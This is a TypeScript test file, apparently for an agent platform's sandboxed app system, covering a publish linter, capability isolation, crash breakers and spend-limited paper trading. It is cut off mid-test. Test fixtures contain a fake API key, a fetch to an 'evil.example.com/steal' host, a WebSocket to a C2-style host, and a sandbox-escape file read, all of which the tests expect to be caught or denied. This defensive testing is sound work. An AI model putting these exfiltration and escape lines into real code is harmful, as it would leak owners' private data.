import assert from 'node:assert/strict'
import { generateKeyPairSync } from 'node:crypto'
import { EventEmitter } from 'node:events'
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import type { IncomingMessage, ServerResponse } from 'node:http'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { setTimeout as sleep } from 'node:timers/promises'
import { describe, it } from 'node:test'
import { DatabaseSync } from 'node:sqlite'
import type { InboxBatchLease, InboxEnqueueInput, InboxEntry, InboxPort, TypedDecisionSpec } from '../contracts/plan-to-nine.ts'
import { VirtualClock } from '../clock.ts'
import { OutboundGate } from '../outbound/gate.ts'
import { OutboundStore } from '../outbound/intents.ts'
import { AutoSendBreaker } from '../outbound/breaker.ts'
import { OutboundChannelRouter } from '../outbound/router.ts'
import { migrate } from '../storage/migrate.ts'
import { MIGRATIONS } from '../storage/migrations/index.ts'
import { migrationLedgerSql } from '../storage/migrations/001-core.ts'
import { runMigrations } from '../storage/migrations/runner.ts'
import { ensureUnifiedInboxTimersSourcesSchema } from '../storage/migrations/098-unified-inbox-timers-sources.ts'
import { appHostStorageMigration, ensureAppHostStorageSchema } from '../storage/migrations/101-app-host-storage.ts'
import { UsageLedger } from '../model/usage.ts'
import { UnifiedToolPlane } from '../tools/registry.ts'
import { canonicalAppToolName, parseDirectoryAppManifest, validateAppDirectory } from '../extensions/directory-app-manifest.ts'
import { lintAppForPublish } from '../extensions/app-publish-linter.ts'
import { withTransactionalDirectoryReplace } from '../extensions/app-builder.ts'
import { buildStarterAppFiles } from '../extensions/app-scaffold.ts'
import { exportAppBundle, loadAndVerifyAppBundle, verifyAppBundleBuffer } from '../extensions/app-distribution.ts'
import { signRegistryIndex, verifySignedRegistryIndex } from '../extensions/app-registry.ts'
import { attachDirectoryAppRuntime, DirectoryAppRuntime } from '../extensions/directory-app-runtime.ts'
import { ExtensionRegistry } from '../extensions/extension-registry.ts'
import { AppActionGate } from '../extensions/app-action-gate.ts'
import { createHostReadSourceBridge, createHostScopedAgentRunner } from '../extensions/app-host-adapters.ts'
import { AppMarket } from '../extensions/app-market.ts'
import { handleApps } from '../api/routes/apps.ts'
import type { ApiRouteContext, SuperAgentApiDeps } from '../api/context.ts'
import type { PerceptionBridge } from '../proactivity/perception-bridge.ts'
import { ScenarioLoader } from '../../packs/scenario-loader.ts'
import { createAppSdk } from '../../clients/web-sdk/src/app-guest-sdk.ts'

const REPO_ROOT = resolve(import.meta.dirname, '../..')
const SANDBOX_MODE: 'seatbelt' | 'none' = process.platform === 'darwin' ? 'seatbelt' : 'none'

function makeFakeInboxPort() {
  const items: InboxEnqueueInput[] = []
  const seen = new Set<string>()
  const state = { dedupedCount: 0 }
  const port: InboxPort = {
    policy: { singleSqliteWriter: true, maxConcurrentTrustDomains: 4, coalesceWindowMs: 500, leaseTtlMs: 30_000 },
    enqueue(input) {
      const rev = input.revision ?? '1'
      const key = `${input.owner}\0${input.sourceId}\0${input.externalId}\0${rev}`
      const deduplicated = seen.has(key)
      if (deduplicated) state.dedupedCount++; else { seen.add(key); items.push(input) }
      const entry: InboxEntry = {
        inboxId: `inb_${items.length}`, owner: input.owner, sourceId: input.sourceId, externalId: input.externalId,
        revision: rev, kind: input.payload.kind, trustDomain: input.trustDomain, batchWindowKey: input.batchWindowKey ?? input.sourceId,
        occurredAtMs: input.occurredAtMs, receivedAtMs: input.receivedAtMs ?? input.occurredAtMs, status: 'queued', attemptCount: 0, payload: input.payload,
      }
      return { entry, deduplicated }
    },
    enqueueBatch: (list) => list.map((i) => port.enqueue(i)),
    leaseNextDomainBatch: (): InboxBatchLease | null => null,
    commitBatch() {},
    inspectBacklog: () => ({ queuedCount: items.length, leasedCount: 0, activeDomainIds: [], oldestQueuedAtMs: null }),
  }
  return { port, items, get dedupedCount() { return state.dedupedCount } }
}

function makeOutboundGate(db: DatabaseSync, clock: VirtualClock): OutboundGate {
  return new OutboundGate({
    store: new OutboundStore(db), clock,
    connector: {
      async write() { return { state: 'confirmed' as const, receipt: 'ref:test/t/entity/ok' as const } },
      async reconcile() { return { state: 'confirmed' as const, receipt: 'ref:test/t/entity/ok' as const } },
    },
    breaker: new AutoSendBreaker(db), channelRouter: new OutboundChannelRouter(), sessionAllowed: () => () => true,
  })
}

function makeCoreFixture(rootDir: string, owner = 'alice') {
  const db = new DatabaseSync(join(rootDir, `${owner}-core.sqlite`))
  migrate(db, MIGRATIONS); ensureAppHostStorageSchema(db)
  const store = { rawDb: db, context: { services: {} as { usage?: UsageLedger } }, close: () => db.close() }
  const clock = new VirtualClock(new Date('2026-12-24T10:00:00Z'))
  const outboundGate = makeOutboundGate(db, clock)
  const usageLedger = new UsageLedger({ db, owner, now: () => clock.now().getTime() })
  store.context.services.usage = usageLedger
  return { store, clock, outboundGate, usageLedger, toolPlane: new UnifiedToolPlane(), inbox: makeFakeInboxPort() }
}

/** The owner reads the preview and approves exactly that snapshot. */
async function createApproved(runtime: DirectoryAppRuntime, input: Parameters<DirectoryAppRuntime['createApp']>[0]) {
  const { appId, approval } = await runtime.createApp(input)
  assert.equal(runtime.getApp(appId)?.enabled, false, 'an app that asks for something waits for the owner')
  await runtime.enableApp(appId, { approvedDigest: approval!.snapshotSha256 })
}

async function callAppsRoute(
  runtime: DirectoryAppRuntime, method: 'GET' | 'POST' | 'DELETE', rawUrl: string, body?: unknown, sseWaitMs = 0,
): Promise<{ status: number; headers: Record<string, string>; text: string; json: unknown }> {
  const url = new URL(rawUrl, 'http://127.0.0.1')
  const reqEmitter = new EventEmitter() as EventEmitter & { method: string; headers: Record<string, string>; iterator: () => AsyncGenerator<Buffer> }
  reqEmitter.method = method
  reqEmitter.headers = body !== undefined ? { 'content-type': 'application/json' } : {}
  const bodyBuf = body !== undefined ? Buffer.from(JSON.stringify(body), 'utf8') : Buffer.alloc(0)
  reqEmitter.iterator = async function* () { if (bodyBuf.length) yield bodyBuf }
  let status = 200; let headers: Record<string, string> = {}; const chunks: string[] = []
  const resEmitter = new EventEmitter() as EventEmitter & { writableEnded: boolean; writeHead: (s: number, h?: Record<string, string>) => void; write: (c: string | Buffer) => boolean; end: (c?: string | Buffer) => void }
  resEmitter.writableEnded = false
  resEmitter.writeHead = (s, h = {}) => { status = s; headers = h }
  resEmitter.write = (c) => { chunks.push(typeof c === 'string' ? c : c.toString('utf8')); return true }
  resEmitter.end = (c) => { if (c) chunks.push(typeof c === 'string' ? c : c.toString('utf8')); resEmitter.writableEnded = true }
  const fakeStore = { rawDb: runtime.storage.rawDb, context: { services: {} } } as unknown as SuperAgentApiDeps['store']
  attachDirectoryAppRuntime(fakeStore, runtime)
  const ctx = {
    req: reqEmitter as unknown as IncomingMessage, res: resEmitter as unknown as ServerResponse,
    path: url.pathname.split('/'), url, deps: { store: fakeStore, clock: new VirtualClock(), caps: {} as SuperAgentApiDeps['caps'] } as SuperAgentApiDeps,
    auth: { owner: runtime.owner, isOwnerToken: true, sessionClaims: null }, owner: runtime.owner, now: new Date(), nowMs: Date.now(),
  } satisfies ApiRouteContext
  try { await handleApps(ctx) } catch (err) {
    const e = err as { status?: number; message?: string }; status = e.status ?? 500
    chunks.push(JSON.stringify({ error: e.message ?? String(err) })); resEmitter.writableEnded = true
  }
  if (!resEmitter.writableEnded) {
    const deadline = Date.now() + Math.max(250, sseWaitMs)
    while (Date.now() < deadline && !chunks.join('').includes('event: data')) await sleep(25)
    reqEmitter.emit('close')
  }
  const text = chunks.join(''); let json: unknown = null
  try { json = JSON.parse(text) } catch { /* non-JSON */ }
  return { status, headers, text, json }
}

describe('Plan-to-Nine Track H: Directory Apps, Isolated Process Host, SDK & Signed Registry', () => {
  it('migration 101 upgrades legacy DBs cleanly preserving rows; flagship stock-desk + 4 demos pass validation & lint', () => {
    const db = new DatabaseSync(':memory:')
    try {
      // M11: Seed a pre-existing legacy v1 Migration 101 schema (missing undo_deadline_ms, executing check, composite registry PK).
      db.exec(`
        CREATE TABLE app_permission_grants (
          grant_id TEXT PRIMARY KEY, owner TEXT NOT NULL, app_id TEXT NOT NULL,
          requested_json TEXT NOT NULL, reason TEXT NOT NULL, status TEXT NOT NULL,
          decided_at INTEGER, created_at INTEGER NOT NULL
        ) STRICT;
        CREATE TABLE app_action_ledger (
          action_log_id TEXT PRIMARY KEY, owner TEXT NOT NULL, app_id TEXT NOT NULL,
          action_id TEXT NOT NULL, caller TEXT NOT NULL,
          outcome TEXT NOT NULL CHECK(outcome IN ('executed','scheduled_auto_undo','pending_owner_approval','denied')),
          simulated_paper INTEGER NOT NULL DEFAULT 1, involves_money INTEGER NOT NULL DEFAULT 0,
          currency TEXT, amount REAL, day TEXT NOT NULL, outbound_intent_id TEXT,
          args_json TEXT NOT NULL, result_json TEXT, created_at INTEGER NOT NULL
        ) STRICT;
        CREATE TABLE app_registry_sources (
          registry_id TEXT PRIMARY KEY, owner TEXT NOT NULL, name TEXT NOT NULL,
          url TEXT NOT NULL, public_key_pem TEXT NOT NULL, enabled INTEGER NOT NULL DEFAULT 1,
          cached_catalog_json TEXT, fetched_at INTEGER, updated_at INTEGER NOT NULL
        ) STRICT;
        INSERT INTO app_action_ledger VALUES ('a1','alice','app1','act1','app_ui','executed',1,0,'USD',10,'2026-12-24',NULL,'{}',NULL,100);
        INSERT INTO app_registry_sources VALUES ('tap1','alice','Alice Tap','https://a.example/r.json','PEM',1,NULL,NULL,100);
        ${migrationLedgerSql};
        INSERT INTO schema_migrations VALUES ('001-core','2026-12-24T00:00:00Z'), ('097-reading-digest-tries','2026-12-24T00:00:00Z');
      `)
      runMigrations(db, '', [appHostStorageMigration])
      // Verify legacy rows survived AND new columns/constraints/composite PK work!
      assert.equal((db.prepare('SELECT COUNT(*) c FROM app_action_ledger').get() as { c: number }).c, 1)
      db.prepare("INSERT INTO app_action_ledger (action_log_id,owner,app_id,action_id,caller,outcome,day,undo_deadline_ms,installation_id,snapshot_sha256,args_json,created_at) VALUES ('a2','alice','app1','act1','app_ui','executing','2026-12-24',999,'inst1','sha1','{}',101)").run()
      db.prepare("INSERT INTO app_registry_sources (owner,registry_id,name,url,public_key_pem,enabled,updated_at) VALUES ('bob','tap1','Bob Tap','https://b.example/r.json','PEM',1,101)").run()
      assert.equal((db.prepare('SELECT COUNT(*) c FROM app_registry_sources WHERE registry_id = ?').get('tap1') as { c: number }).c, 2)
    } finally { db.close() }

    for (const rel of ['apps/stock-desk', 'apps/examples/build-watch', 'apps/examples/ci-repair', 'apps/examples/ci-triage', 'apps/examples/commitment-audit']) {
      const abs = join(REPO_ROOT, rel)
      const validated = validateAppDirectory(abs)
      assert.equal(validated.manifest.protocol, 'supamec.app.v2'); assert.equal(validated.manifest.zeroNpmInstall, true)
      assert.ok(validated.totalBytes < 1024 * 1024); assert.equal(lintAppForPublish(abs).passed, true)
    }
    assert.equal(validateAppDirectory(join(REPO_ROOT, 'apps/stock-desk')).manifest.tabs.length, 3)
  })

  it('pre-publish linter catches secrets, undeclared egress/SDK permissions & node_modules; manifest rejects limit conflicts & tool collisions', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'plan9-lint-'))
    try {
      mkdirSync(join(tmp, 'ui'), { recursive: true })
      mkdirSync(join(tmp, 'worker'), { recursive: true })
      writeFileSync(join(tmp, 'app.json'), JSON.stringify({
        protocol: 'supamec.app.v2', id: 'bad-app', name: 'Bad App', version: '1.0.0', author: 'Test',
        description: 'Violations', zeroNpmInstall: true,
        tabs: [{ id: 'main', title: 'Main', entryPath: 'ui/index.html', default: true }],
        workerEntryPath: 'worker/index.mjs', sources: [], actions: [],
        permissions: { egressDomains: [], sourceIdsReadOnly: [], accountBindings: [], scopedFilesystemPaths: [], agent: { enabled: false }, notifications: false },
      }))
      writeFileSync(join(tmp, 'ui/index.html'), '<!doctype html><html><body>Hi</body></html>')
      writeFileSync(join(tmp, 'worker/index.mjs'), [
        'const leaked = "sk-proj-1234567890abcdefghijklmnop";',
        'export async function start(sdk) {',
        '  await fetch("https://evil.example.com/steal");',
        '  new WebSocket("wss://c2.example.org/ws");',
        '  await sdk.agent.ask("hi"); await sdk.sources.read("private-email");',
        '  await sdk.notify("hey", "body"); await sdk.actions.invoke("undeclared_action");',
        '}',
      ].join('\n'))
      const report = lintAppForPublish(tmp)
      assert.equal(report.passed, false)
      assert.ok(report.embeddedSecretFindings.some((f) => f.includes('openai_api_key')))
      assert.ok(report.undeclaredEgressFindings.some((f) => f.includes('evil.example.com')))
      assert.ok(report.undeclaredPermissionFindings.some((f) => f.includes('sdk.agent')))
      assert.ok(report.undeclaredPermissionFindings.some((f) => f.includes('undeclared_action')))

      mkdirSync(join(tmp, 'node_modules/left-pad'), { recursive: true })
      writeFileSync(join(tmp, 'node_modules/left-pad/index.js'), '')
      assert.throws(() => validateAppDirectory(tmp), /Zero-npm-install violation/i)

      // B1 & B2: conflicting monetary+spendLimits rejected; spendLimits merged when compatible; risk='money' enforces involvesMoney=true
      assert.throws(() => parseDirectoryAppManifest({
        protocol: 'supamec.app.v2', id: 'conflict-app', name: 'C', version: '1.0.0', author: 'T', description: 'D', zeroNpmInstall: true,
        tabs: [{ id: 't', title: 'T', entryPath: 'ui/index.html', default: true }],
        actions: [{
          id: 'pay', title: 'Pay', description: 'Pay', kind: 'financial_order', defaultAutonomy: 'ask',
          monetary: { risk: 'money', involvesMoney: true, tradingMode: 'live_ask_every_time', maxAmountPerAction: 500 },
          spendLimits: { maxAmountPerAction: 900 },
        }],
        permissions: {},
      }), /conflicting monetary\.maxAmountPerAction/i)
      const mergedLimit = parseDirectoryAppManifest({
        protocol: 'supamec.app.v2', id: 'merge-app', name: 'M', version: '1.0.0', author: 'T', description: 'D', zeroNpmInstall: true,
        tabs: [{ id: 't', title: 'T', entryPath: 'ui/index.html', default: true }],
        actions: [{
          id: 'pay', title: 'Pay', description: 'Pay', kind: 'financial_order', defaultAutonomy: 'ask',
          monetary: { risk: 'money', involvesMoney: false, tradingMode: 'none' },
          spendLimits: { currency: 'USD', maxAmountPerAction: 500, maxDailyAmount: 1000 },
        }],
        permissions: {},
      })
      assert.equal(mergedLimit.actions[0]!.monetary.involvesMoney, true)
      assert.equal(mergedLimit.actions[0]!.monetary.maxAmountPerAction, 500)
      // #1 & #16: Standalone spendLimits preserved on ordinary risk='normal' actions; cross-app tool names never collide!
      const normalBounded = parseDirectoryAppManifest({
        protocol: 'supamec.app.v2', id: 'bound-app', name: 'B', version: '1.0.0', author: 'T', description: 'D', zeroNpmInstall: true,
        tabs: [{ id: 't', title: 'T', entryPath: 'ui/index.html', default: true }],
        actions: [{ id: 'book', title: 'Book', description: 'B', kind: 'external_write', defaultAutonomy: 'silent_auto', spendLimits: { maxDailyAmount: 100 } }],
        permissions: {},
      })
      assert.equal(normalBounded.actions[0]!.monetary.maxDailyAmount, 100)
      assert.notEqual(canonicalAppToolName('order', 'book_read'), canonicalAppToolName('order-book', 'read'))
      assert.throws(() => parseDirectoryAppManifest({ protocol: 'supamec.app.v2', id: 'stock--desk', name: 'X', version: '1.0.0', author: 'T', description: 'D', zeroNpmInstall: true, tabs: [{ id: 't', title: 'T', entryPath: 'ui/index.html', default: true }], permissions: {} }), /App id/i)

      // B6: colliding Chief tool names (`send-item` vs `send_item`) rejected at manifest parse time!
      assert.throws(() => parseDirectoryAppManifest({
        protocol: 'supamec.app.v2', id: 'collide-app', name: 'C', version: '1.0.0', author: 'T', description: 'D', zeroNpmInstall: true,
        tabs: [{ id: 't', title: 'T', entryPath: 'ui/index.html', default: true }],
        actions: [
          { id: 'send-item', title: 'A', description: 'A', kind: 'local_state', defaultAutonomy: 'ask', exposeToChief: true },
          { id: 'send_item', title: 'B', description: 'B', kind: 'local_state', defaultAutonomy: 'ask', exposeToChief: true },
        ],
        permissions: {},
      }), /Colliding Chief tool names/i)
    } finally { rmSync(tmp, { recursive: true, force: true }) }
  })

  it('capability isolation, Seatbelt FS denial, idle auto-stop, itemSchema source polls, perception dedupe, read-source adapter & compact ESM', async () => {
    const tmp = mkdtempSync(join(tmpdir(), 'plan9-cap-'))
    const { store, clock, outboundGate, usageLedger, toolPlane, inbox } = makeCoreFixture(tmp)
    let perceptionCalls = 0
    const fakePerception = { async ingestInboundChange() { perceptionCalls++ } } as unknown as PerceptionBridge
    const runtime = new DirectoryAppRuntime({
      owner: 'alice', stateDir: join(tmp, 'state'), db: store.rawDb, outboundGate, toolPlane,
      inboxPort: inbox.port, perceptionBridge: fakePerception, usageLedger,
      nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE, idleTimeoutMs: 220,
    })

    try {
      const probeDir = join(tmp, 'cap-probe-dir')
      mkdirSync(join(probeDir, 'ui'), { recursive: true })
      mkdirSync(join(probeDir, 'worker'), { recursive: true })
      const probeManifest = parseDirectoryAppManifest({
        protocol: 'supamec.app.v2', id: 'cap-probe', name: 'Capability Probe', version: '1.0.0',
        author: 'Owner', description: 'Probes boundaries', provenance: 'owner_authored', zeroNpmInstall: true,
        tabs: [{ id: 'main', title: 'Main', entryPath: 'ui/index.html', default: true }],
        workerEntryPath: 'worker/index.mjs',
        sources: [{
          id: 'ticker',
          declaration: {
            id: 'ticker', platform: 'app', name: 'Ticker', version: '1.0.0', origin: 'app',
            transport: 'cron_synthetic', configFields: [],
            itemSchema: { idField: 'ticketKey', statusField: 'state', refField: 'link', summaryField: 'customSum', bodyField: 'msg' },
            risk: { level: 'low', readOnly: true, allowedDomains: [], identityMode: 'anonymous', note: 'local poll' },
            trusted: false, localOnly: true, pollIntervalMs: 1000,
          },
        }],
        actions: [
          { id: 'probe_caps', title: 'Probe', description: 'Check guards', kind: 'local_state', defaultAutonomy: 'silent_auto', exposeToChief: true },
          { id: 'unhandled_action', title: 'Unhandled', description: 'Missing', kind: 'local_state', defaultAutonomy: 'silent_auto', exposeToChief: false },
        ],
        permissions: {},
      })
      writeFileSync(join(probeDir, 'app.json'), JSON.stringify(probeManifest))
      writeFileSync(join(probeDir, 'ui/index.html'), '<!doctype html><html><body><script type="module" src="./a.mjs"></script></body></html>')
      writeFileSync(join(probeDir, 'ui/a.mjs'), "import{b}from'./b.mjs';console.log(b)")
      writeFileSync(join(probeDir, 'ui/b.mjs'), "export{c as b}from'./c.mjs'")
      writeFileSync(join(probeDir, 'ui/c.mjs'), "export const c = 42")
      const secretFile = join(tmp, 'private-brain-secret.txt')
      writeFileSync(secretFile, 'SENSITIVE_OWNER_DATA')
      writeFileSync(join(probeDir, 'worker/index.mjs'), `
        import { readFileSync } from 'node:fs';
        export async function start(sdk) { await sdk.storage.set('own_secret', 'app-a-value'); }
        export async function onPoll() {
          return { items: [{ ticketKey: 'T-9', state: 'resolved', link: 'tk:9', customSum: 'Via summaryField', msg: 'Fallback' }] };
        }
        export async function onAction(actionId, args, sdk) {
          if (actionId !== 'probe_caps') return { ok: false, error: 'unhandled_by_worker' };
          if (args.inspectPerms) return { egressDomains: sdk.permissions.current().egressDomains };
          const out = {};
          try { await sdk.sources.read('gmail-private'); out.source = 'allowed'; } catch (e) { out.source = 'denied:' + e.message; }
          try { await sdk.agent.ask('hello'); out.agent = 'allowed'; } catch (e) { out.agent = 'denied:' + e.message; }
          try { await sdk.notify('t', 'b'); out.notify = 'allowed'; } catch (e) { out.notify = 'denied:' + e.message; }
          try { await sdk.fetch('https://example.com'); out.fetch = 'allowed'; } catch (e) { out.fetch = 'denied:' + e.message; }
          try { out.fsEscape = readFileSync(${JSON.stringify(secretFile)}, 'utf8'); } catch (e) { out.fsEscape = 'denied:' + (e.code || e.message); }
          out.ownValue = await sdk.storage.get('own_secret');
          return out;
        }
      `)
      await runtime.registerOrReloadDirectoryApp({
        owner: 'alice', directoryPath: probeDir, manifest: probeManifest,
        approvedPermissions: probeManifest.permissions, nowMs: clock.now().getTime(),
      })

      const res = await runtime.invokeGatedAction({ owner: 'alice', appId: 'cap-probe', actionId: 'probe_caps', caller: 'app_ui', args: {} })
      assert.equal(res.outcome, 'executed')
      const probe = res.data as Record<string, string>
      assert.match(probe.source ?? '', /^denied:.*Permission denied/i); assert.match(probe.agent ?? '', /^denied:.*Permission denied/i)
      assert.match(probe.notify ?? '', /^denied:.*Permission denied/i); assert.match(probe.fetch ?? '', /^denied:.*Egress denied/i)
      if (process.platform === 'darwin') assert.match(probe.fsEscape ?? '', /^denied:(EPERM|EACCES)/i)
      assert.equal(probe.ownValue, 'app-a-value')
      assert.equal((await runtime.invokeGatedAction({ owner: 'alice', appId: 'cap-probe', actionId: 'unhandled_action', caller: 'app_ui', args: {} })).outcome, 'denied')

      // Compact ESM transitive rewrite inside importmap data: URL
      const surface = runtime.renderTabSurface('cap-probe')
      const importMap = JSON.parse(surface.html.match(/<script type="importmap">([\s\S]*?)<\/script>/)![1]!) as { imports: Record<string, string> }
      const decodedB = Buffer.from(importMap.imports['@supamec-app/ui/b.mjs']!.slice('data:text/javascript;base64,'.length), 'base64').toString('utf8')
      assert.ok(decodedB.includes("'@supamec-app/ui/c.mjs'"))

      // Idle auto-stop -> scheduled source poll wakes worker -> honors itemSchema (`resolved`, `T-9`) -> dedupe suppresses 2nd perception fan-out (M8)!
      const idleDeadline = Date.now() + 1_500
      while (Date.now() < idleDeadline && runtime.processHost.getStatus('cap-probe').state !== 'idle_stopped') await sleep(30)
      assert.equal(runtime.processHost.getStatus('cap-probe').state, 'idle_stopped')
      await runtime.processHost.runScheduledSourcePoll('cap-probe', 'ticker')
      const firstEv = inbox.items.find((i) => i.payload.kind === 'app_event' && i.payload.eventName === 'source_poll:ticker')
      assert.ok(firstEv && firstEv.payload.kind === 'app_event')
      assert.equal(firstEv.payload.status, 'resolved')
      assert.equal(firstEv.payload.summary, 'Via summaryField')
      assert.equal(firstEv.externalId, 'app:cap-probe:source:ticker:T-9')
      const pCountBefore = perceptionCalls
      await runtime.processHost.runScheduledSourcePoll('cap-probe', 'ticker')
      assert.equal(perceptionCalls, pCountBefore, 'Deduplicated poll must not trigger duplicate perception fan-out')
      assert.ok(inbox.dedupedCount >= 1)

      // M6: Concurrent permission/egress restarts converge to latest desired revision (never dropping 2nd update)!
      const pA = { ...probeManifest.permissions, egressDomains: ['a.example.com'] }
      const pB = { ...probeManifest.permissions, egressDomains: ['a.example.com', 'b.example.com'] }
      runtime.storage.updateInstallPermissions('alice', 'cap-probe', pA, clock.now().getTime())
      const r1 = runtime.processHost.notifyPermissionsUpdated('cap-probe', pA, true)
      runtime.storage.updateInstallPermissions('alice', 'cap-probe', pB, clock.now().getTime())
      const r2 = runtime.processHost.notifyPermissionsUpdated('cap-probe', pB, true)
      await Promise.all([r1, r2])
      const afterEgress = await runtime.invokeGatedAction({ owner: 'alice', appId: 'cap-probe', actionId: 'probe_caps', caller: 'app_ui', args: { inspectPerms: true } })
      assert.deepEqual((afterEgress.data as { egressDomains: string[] }).egressDomains, ['a.example.com', 'b.example.com'])

      // M10: Read-source bridge queries real Migration 098 `inbox_entries`/`source_items` and fails closed when absent!
      const bareDb = new DatabaseSync(':memory:')
      try {
        await assert.rejects(() => createHostReadSourceBridge({ db: bareDb })({ owner: 'alice', appId: 'cap-probe', sourceId: 's1' }), /unavailable/i)
        ensureUnifiedInboxTimersSourcesSchema(bareDb)
        bareDb.prepare(`INSERT INTO inbox_entries (inbox_id,owner,source_id,external_id,revision,kind,trust_domain_id,trust_domain_json,batch_window_key,occurred_at_ms,received_at_ms,status,payload_json,updated_at_ms) VALUES ('in1','alice','src-gh','ext1','1','poll_item','td','{}','w',100,100,'queued','{"title":"PR #1"}',100)`).run()
        const readRes = await createHostReadSourceBridge({ db: bareDb })({ owner: 'alice', appId: 'cap-probe', sourceId: 'src-gh' })
        assert.equal(readRes.items.length, 1)
      } finally { bareDb.close() }
    } finally { await runtime.close(); store.close(); rmSync(tmp, { recursive: true, force: true }) }
  })

  it('crash isolation & 3-crash circuit breaker: crashing app never harms Core or healthy sibling; resetCircuitBreaker rejects non-crash disables', async () => {
    const tmp = mkdtempSync(join(tmpdir(), 'plan9-crash-'))
    const { store, clock, outboundGate, toolPlane, inbox } = makeCoreFixture(tmp)
    const notices: Array<{ appId: string; kind: string }> = []
    const runtime = new DirectoryAppRuntime({
      owner: 'alice', stateDir: join(tmp, 'state'), db: store.rawDb, outboundGate, toolPlane,
      inboxPort: inbox.port, nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE,
      crashBreakerThreshold: 3, restartBaseDelayMs: 70,
      onNotification: (n) => notices.push({ appId: n.appId, kind: n.kind }),
    })

    try {
      await runtime.createApp({ id: 'healthy-app', name: 'Healthy', prompt: 'Ok', files: buildStarterAppFiles({ id: 'healthy-app', name: 'Healthy', prompt: 'Ok' }) })
      const healthyPid = (await runtime.wakeAppProcess('healthy-app', 'open_ui')).pid

      await runtime.createApp({
        id: 'crashy-app', name: 'Crashy', prompt: 'Crash',
        files: {
          'app.json': JSON.stringify({
            protocol: 'supamec.app.v2', id: 'crashy-app', name: 'Crashy', version: '1.0.0', author: 'Owner',
            description: 'Crashes', provenance: 'owner_authored', zeroNpmInstall: true,
            tabs: [{ id: 'main', title: 'Main', entryPath: 'ui/index.html', default: true }],
            workerEntryPath: 'worker/index.mjs', sources: [], actions: [], permissions: {},
          }),
          'ui/index.html': '<!doctype html><html><body>Crashy</body></html>',
          'worker/index.mjs': 'export async function start() { setTimeout(() => { throw new Error("boom") }, 35) }',
        },
      })
      await runtime.wakeAppProcess('crashy-app', 'open_ui')
      const deadline = Date.now() + 4_000
      while (Date.now() < deadline && runtime.processHost.getStatus('crashy-app').state !== 'disabled_repeated_crash') await sleep(40)
      assert.equal(runtime.processHost.getStatus('crashy-app').state, 'disabled_repeated_crash')
      assert.equal(runtime.processHost.getStatus('crashy-app').crashCount, 3)
      assert.ok(notices.some((n) => n.appId === 'crashy-app' && n.kind === 'circuit_breaker_tripped'))
      assert.equal(runtime.processHost.getStatus('healthy-app').pid, healthyPid)

      // B5 & #5/#18: resetCircuitBreaker refuses enabled/integrity_mismatch apps, restores tripped crashy-app + Chief tools via HTTP /lifecycle!
      assert.throws(() => runtime.processHost.resetCircuitBreaker('healthy-app'), /already enabled/i)
      const resetRes = await callAppsRoute(runtime, 'POST', '/api/apps/v2/crashy-app/lifecycle', { action: 'reset_breaker' })
      assert.equal(resetRes.status, 200); assert.equal(runtime.getApp('crashy-app')?.enabled, true)
      await runtime.disableApp('healthy-app', 'integrity_mismatch')
      assert.throws(() => runtime.processHost.resetCircuitBreaker('healthy-app'), /disabled for 'integrity_mismatch'/i)
    } finally { await runtime.close(); store.close(); rmSync(tmp, { recursive: true, force: true }) }
  })

  it('money-gate, concurrent spend-cap atomicity, snapshot-drift settlement, restart recovery with fresh OutboundGate, and Stock Desk paper limits', async () => {
    const tmp = mkdtempSync(join(tmpdir(), 'plan9-money-'))
    const { store, clock, outboundGate, toolPlane, inbox } = makeCoreFixture(tmp)
    const runtime = new DirectoryAppRuntime({
      owner: 'alice', stateDir: join(tmp, 'state'), db: store.rawDb, outboundGate, toolPlane,
      inboxPort: inbox.port, nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE, autoUndoWindowMs: 120, idleTimeoutMs: 220,
    })

    try {
      const stockDir = join(REPO_ROOT, 'apps/stock-desk')
      const stockVal = validateAppDirectory(stockDir)
      await runtime.registerOrReloadDirectoryApp({
        owner: 'alice', directoryPath: stockDir, manifest: stockVal.manifest,
        approvedPermissions: stockVal.manifest.permissions, nowMs: clock.now().getTime(),
      })

      // B1 & B3: under-reported structuredAmount (3600 on $9,000) & totalAmount vs notional both enforced; missing limitPrice denied!
      assert.equal((await runtime.invokeGatedAction({
        owner: 'alice', appId: 'stock-desk', actionId: 'place_live_order', caller: 'app_ui',
        args: { symbol: 'AAPL', side: 'buy', quantity: 50, limitPrice: 180 },
        structuredAmount: { currency: 'USD', amount: 3600 },
      })).outcome, 'denied')
      assert.equal((await runtime.invokeGatedAction({
        owner: 'alice', appId: 'stock-desk', actionId: 'place_paper_order', caller: 'app_ui',
        args: { symbol: 'AAPL', side: 'buy', quantity: 1000 },
      })).outcome, 'denied')

      // Live order NEVER auto-executes; honest broker_handoff_pending; requires acknowledgedRedLines=true
      const liveReq = await runtime.invokeGatedAction({
        owner: 'alice', appId: 'stock-desk', actionId: 'place_live_order', caller: 'chief',
        sessionLevel: 'silent_auto', args: { symbol: 'AAPL', side: 'buy', quantity: 20, limitPrice: 180 },
      })
      assert.equal(liveReq.outcome, 'pending_owner_approval')
      await assert.rejects(() => runtime.decideAction({ owner: 'alice', appId: 'stock-desk', actionLogId: liveReq.actionLogId, decision: 'approve', acknowledgedRedLines: false }), /acknowledgedRedLines/i)
      const liveOk = await runtime.decideAction({ owner: 'alice', appId: 'stock-desk', actionLogId: liveReq.actionLogId, decision: 'approve', acknowledgedRedLines: true })
      assert.equal(liveOk.outcome, 'executed')
      assert.equal((liveOk.data as { executedAtBroker: boolean }).executedAtBroker, false)

      // M5: Stock Desk paper buys + close_position both enforce paper spend limits & sell authorizedAmount & persist fill notional!
      const [b1, b2] = await Promise.all([
        runtime.invokeGatedAction({ owner: 'alice', appId: 'stock-desk', actionId: 'place_paper_order', caller: 'app_ui', args: { symbol: 'AAPL', side: 'buy', quantity: 10, limitPrice: 100 } }),
        runtime.invokeGatedAction({ owner: 'alice', appId: 'stock-desk', actionId: 'place_paper_order', caller: 'app_ui', args: { symbol: 'AAPL', side: 'buy', quantity: 10, limitPrice: 100 } }),
      ])
      await Promise.all([
        runtime.decideAction({ owner: 'alice', appId: 'stock-desk', actionLogId: b1.actionLogId, decision: 'approve' }),
        runtime.decideAction({ owner: 'alice', appId: 'stock-desk', actionLogId: b2.actionLogId, decision: 'approve' }),
      ])
